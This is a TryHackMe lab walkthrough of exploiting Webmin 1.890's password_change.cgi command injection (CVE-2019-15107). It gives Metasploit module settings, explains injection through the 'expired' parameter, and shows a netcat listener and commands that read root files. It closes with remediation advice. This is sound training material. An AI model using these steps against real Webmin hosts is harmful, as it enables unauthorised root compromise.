# AttackerKB — TryHackMe Walkthrough

A walkthrough of the **AttackerKB** lab report, covering Linux network reconnaissance, HTTPS and TLS certificate inspection, Webmin enumeration, exploitation of **Webmin 1.890** through the `password_change.cgi` command-injection vulnerability (**CVE-2019-15107**), and manual validation of the same issue using crafted HTTP requests.

The target exposes SSH on port `22` and Webmin on port `10000`. The report follows the Webmin service over HTTPS, inspects its TLS certificate, and identifies the hostname `source`. Webmin 1.890 is then assessed against the `password_change.cgi` command-injection issue. The report first uses the Metasploit module to obtain a command shell, then demonstrates the underlying request behavior manually: the endpoint accepts a POST request where the `expired` parameter can carry a command payload. A successful `whoami` check returns `root`, confirming command execution in a privileged context. A reverse-shell payload is then used to establish a root shell.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, hostnames, callback addresses, and flags are lab-specific. Do not reuse payloads against third-party systems.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine / Report | AttackerKB |
| Hostname identified | `source` |
| Difficulty | Easy |
| Operating System | Linux (Ubuntu indicated by the SSH banner) |
| Machine Type | Boot2Root |
| Primary Services | SSH (22), Webmin (10000) |
| SSH Service | OpenSSH 7.6p1 Ubuntu |
| Web Management | Webmin 1.890 |
| Webmin Protocol | HTTPS |
| Initial Vulnerability | Webmin `password_change.cgi` command injection |
| CVE | CVE-2019-15107 |
| Initial Access | Remote command execution through Webmin |
| Execution Context | `root` |
| Final Access | Root shell |

## Scope

The assessment covers the exposed SSH and Webmin services, HTTPS redirection and certificate inspection, hostname identification, Webmin version assessment, exploitation of the `password_change.cgi` endpoint, and verification of command execution. The report demonstrates both a Metasploit-assisted exploitation path and a manual HTTP request path using the same vulnerability.

## Objectives

- Enumerate exposed TCP ports and identify service versions.
- Identify Webmin listening on port `10000`.
- Switch from HTTP to HTTPS when accessing the Webmin interface.
- Inspect the TLS certificate and identify the hostname `source`.
- Identify Webmin version `1.890`.
- Review the Webmin `password_change.cgi` command-injection vulnerability.
- Use the relevant Metasploit module to validate exploitation.
- Configure the module's target, callback, and SSL settings.
- Obtain a command shell and verify the execution context.
- Upgrade the shell to an interactive TTY.
- Retrieve the root and user flags shown in the lab report.
- Reproduce the vulnerability manually with a crafted POST request.
- Verify command execution with `whoami`.
- Establish a reverse shell using a controlled callback listener.

## Skills & Tools

`Nmap` · `HTTPS Enumeration` · `TLS Certificate Inspection` · `Webmin` · `CVE-2019-15107` · `AttackerKB` · `Metasploit` · `Burp Suite` · `HTTP POST` · `Command Injection` · `Netcat` · `Bash Reverse Shell` · `TTY Upgrade` · `Linux Privilege Context`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Identify SSH (22) and Webmin (10000)
        |
        v
Switch Webmin access to HTTPS
        |
        v
Inspect TLS certificate and identify hostname: source
        |
        v
Identify Webmin 1.890
        |
        v
Research password_change.cgi command injection
        |
        +-------------------------------+
        |                               |
        v                               v
Metasploit module                 Manual HTTP validation
        |                               |
        v                               v
Configure SSL and callback        Craft POST to password_change.cgi
        |                               |
        v                               v
Execute exploit                   Inject whoami through expired parameter
        |                               |
        v                               v
Command shell as root             Confirm command execution as root
        |                               |
        +---------------+---------------+
                        |
                        v
               Reverse shell as root
                        |
                        v
               TTY upgrade and flags
```

## Walkthrough

### 1. Network Reconnaissance

Start with service and version detection:

```bash
nmap -sC -sV <TARGET_IP>
```

The report identifies two exposed services:

| Port | Service | Observation |
|---|---|---|
| 22 | SSH | OpenSSH 7.6p1 Ubuntu |
| 10000 | HTTP / Webmin | MiniServ 1.890 |

The Webmin service on port `10000` is the primary attack surface. The initial scan identifies MiniServ 1.890, which is an important version clue for the subsequent vulnerability research.

![AttackerKB walkthrough evidence 01](assets/attackerkb-stage-01.png)

### 2. Switch from HTTP to HTTPS

Browse to the Webmin service on port `10000`. The report initially attempts HTTP and receives a browser error indicating that the document follows a different URL. Follow the redirect and access the service over HTTPS:

```text
https://<TARGET_HOST>:10000/
```

Use the hostname discovered from the certificate in place of `<TARGET_HOST>` once it has been confirmed. The Webmin login page is then displayed.

![AttackerKB walkthrough evidence 02](assets/attackerkb-stage-02.png)

### 3. Inspect the TLS Certificate and Identify the Hostname

Inspect the TLS certificate presented by Webmin. The report identifies the hostname `source` from the certificate details. The certificate also identifies the Webmin webserver and includes the contact address `root@source`.

Add the hostname to the attacking machine's hosts file if name resolution is required:

```bash
echo "<TARGET_IP> source" | sudo tee -a /etc/hosts
```

Then access:

```text
https://source:10000/
```

The certificate screenshot provides the hostname clue used for the remaining steps.

![AttackerKB walkthrough evidence 03](assets/attackerkb-stage-03.png)

![AttackerKB walkthrough evidence 04](assets/attackerkb-stage-04.png)

### 4. Identify the Webmin Vulnerability

The report identifies **Webmin 1.890** as affected by the `password_change.cgi` command-injection vulnerability, **CVE-2019-15107**.

The vulnerability allows command execution through a crafted request to the password-change CGI endpoint in affected Webmin configurations. The report references the AttackerKB vulnerability write-up:

[AttackerKB — Webmin password_change.cgi Command Injection](https://attackerkb.com/topics/hxx3zmiCkR/webmin-password-change-cgi-command-injection/vuln-details?referrer=search)

This issue is commonly associated with Webmin versions prior to the fixed release. Confirm the target version and applicable configuration before testing.

![AttackerKB walkthrough evidence 05](assets/attackerkb-stage-05.png)

### 5. Exploitation with Metasploit

The report uses Metasploit because the referenced Ruby exploit is run through the Metasploit framework. Start the console:

```bash
msfconsole
```

Search for and select the Webmin password-change exploit module:

```text
search webmin password
use exploit/linux/http/webmin_backdoor
```

Review the module options before running it:

```text
show options
```

The report configures SSL, the callback port, the attacker's VPN address, and the target address. The values below are placeholders; use the addresses assigned to your own lab session.

```text
set SSL true
set LPORT <CALLBACK_PORT>
set LHOST <ATTACKER_VPN_IP>
set RHOSTS <TARGET_IP>
```

Confirm the target service is using HTTPS on port `10000`, then execute the module:

```text
exploit
```

The report's screenshot shows the module identifying the vulnerable target and opening a command-shell session. The screenshot also records the callback configuration and successful exploitation.

![AttackerKB walkthrough evidence 06](assets/attackerkb-stage-06.png)

### 6. Configure the Callback and Verify the Shell

The report uses a reverse TCP handler and receives a command shell from the target. Once the session opens, verify the execution context:

```bash
whoami
```

The output is:

```text
root
```

This confirms that the command-injection vulnerability provides command execution with root privileges in the lab environment.

![AttackerKB walkthrough evidence 07](assets/attackerkb-stage-07.png)

### 7. Upgrade the Shell and Retrieve the Flags

The report upgrades the command shell to a more interactive Bash session and navigates the filesystem to retrieve the flags:

```bash
SHELL=/bin/bash script -q /dev/null
```

The report then reads the root flag:

```bash
cat /root/root.txt
```

It also reads the user flag:

```bash
cat /home/dark/user.txt
```

The original evidence shows both values:

- Root flag: `THM{UPDATE_YOUR_INSTALL}`
- User flag: `THM{SUPPLY_CHAIN_COMPROMISE}`

These values are included here because they appear in the supplied report; remove them if you prefer to keep your public portfolio write-ups spoiler-free.

![AttackerKB walkthrough evidence 08](assets/attackerkb-stage-08.png)

## Manual Exploitation

The following stages reproduce the request-level behavior described in the report. They are included to explain the vulnerability and its validation, not as a general-purpose payload for unrelated systems.

### 8. Understand the `password_change.cgi` Request

The report explains that the endpoint accepts a POST request with the following form parameters:

- `expired`
- `new1`
- `new2`
- `old`

The report observes that the vulnerable behavior can be triggered using only the `expired` parameter. It also explicitly notes that the request must use HTTPS.

The endpoint is:

```text
https://source:10000/password_change.cgi
```

### 9. Validate Command Execution with `whoami`

Before attempting a reverse shell, the report uses Burp Suite to send a controlled POST request containing a simple identity check. The response indicates that the password-change operation failed, but the command output demonstrates that the injected command executed.

The screenshot shows the request and response pair. The observed `root` result confirms that the endpoint is executing the supplied command in a root context.

![AttackerKB walkthrough evidence 09](assets/attackerkb-stage-09.png)

### 10. Start a Netcat Listener

The report starts a Netcat listener on the attacking machine. The Metasploit path uses a callback port configured in the module; the manual reverse-shell demonstration uses a listener shown on port `4444`.

Example:

```bash
nc -nvlp 4444
```

Keep the listener running while validating the authorized lab request.

![AttackerKB walkthrough evidence 10](assets/attackerkb-stage-10.png)

### 11. Review the Full and Alternative HTTP Requests

The report includes two Burp Suite request examples:

- A full request containing the `expired` parameter and additional password-change fields.
- An alternative request that sends only the `expired` parameter.

Both screenshots demonstrate that the endpoint's input handling is the vulnerable component. The manual proof of concept uses URL-encoded shell syntax to represent the callback command.

![AttackerKB walkthrough evidence 11](assets/attackerkb-stage-11.png)

![AttackerKB walkthrough evidence 12](assets/attackerkb-stage-12.png)

### 12. Interpret the HTTP Response

The report records an HTTP `500` response with a Perl execution error and a message that the password has expired and must be changed. This error response does not by itself prove that the command injection failed. The separate command output and the resulting reverse-shell connection are the evidence that execution occurred.

![AttackerKB walkthrough evidence 13](assets/attackerkb-stage-13.png)

### 13. Confirm the Root Reverse Shell

The final screenshot shows the Netcat listener receiving a connection and a shell running as `root`. Verify the identity in the shell:

```bash
whoami
id
```

The report confirms:

```text
root
```

This completes the manual validation of the Webmin command-injection issue.

![AttackerKB walkthrough evidence 14](assets/attackerkb-stage-14.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Webmin 1.890 exposed on port 10000 | Medium | Exposes a web-based administrative interface |
| Webmin `password_change.cgi` command injection (CVE-2019-15107) | Critical | Enables remote command execution through a crafted request |
| Command execution occurs as root | Critical | Allows complete compromise of the target host |
| Administrative interface accessible over the network | High | Increases exposure of a sensitive management service |

## Remediation Recommendations

- Upgrade Webmin to a version that is not affected by CVE-2019-15107.
- If Webmin is not required, disable the service and remove the exposed management interface.
- Restrict Webmin access to trusted management networks or a VPN.
- Enforce strong authentication and review all Webmin user permissions.
- Disable or restrict password-change functionality where it is not required.
- Validate and safely handle all user-controlled parameters passed to CGI scripts.
- Avoid passing untrusted input to shell commands or interpreters.
- Monitor Webmin access logs and system logs for suspicious requests to `password_change.cgi`.
- Review the host for unexpected processes, accounts, SSH keys, scheduled tasks, and other persistence following suspected exploitation.
- Rotate credentials and rebuild or restore the host from a trusted baseline if root compromise is confirmed.
- Keep the operating system, Webmin, and all management components patched.

## References

- [TryHackMe — Source](https://tryhackme.com/room/source)
- [CVE-2019-15107 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2019-15107)
- [AttackerKB — Webmin password_change.cgi Command Injection](https://attackerkb.com/topics/hxx3zmiCkR/webmin-password-change-cgi-command-injection/vuln-details?referrer=search)
- [Webmin Security Updates](https://www.webmin.com/security.html)
- [Metasploit Framework](https://github.com/rapid7/metasploit-framework)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Burp Suite Documentation](https://portswigger.net/burp/documentation)
- [GNU Bash Manual](https://www.gnu.org/software/bash/manual/)

---

*All 14 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap scan, HTTP-to-HTTPS redirect, Webmin login page, TLS certificate and hostname evidence, AttackerKB vulnerability details, Metasploit module setup, successful exploit and root command shell, TTY upgrade and flag retrieval, manual Burp request/response validation, Netcat listener, full HTTP request, alternative request, HTTP error response, and final root reverse shell. Commands use placeholders for target and callback addresses.*
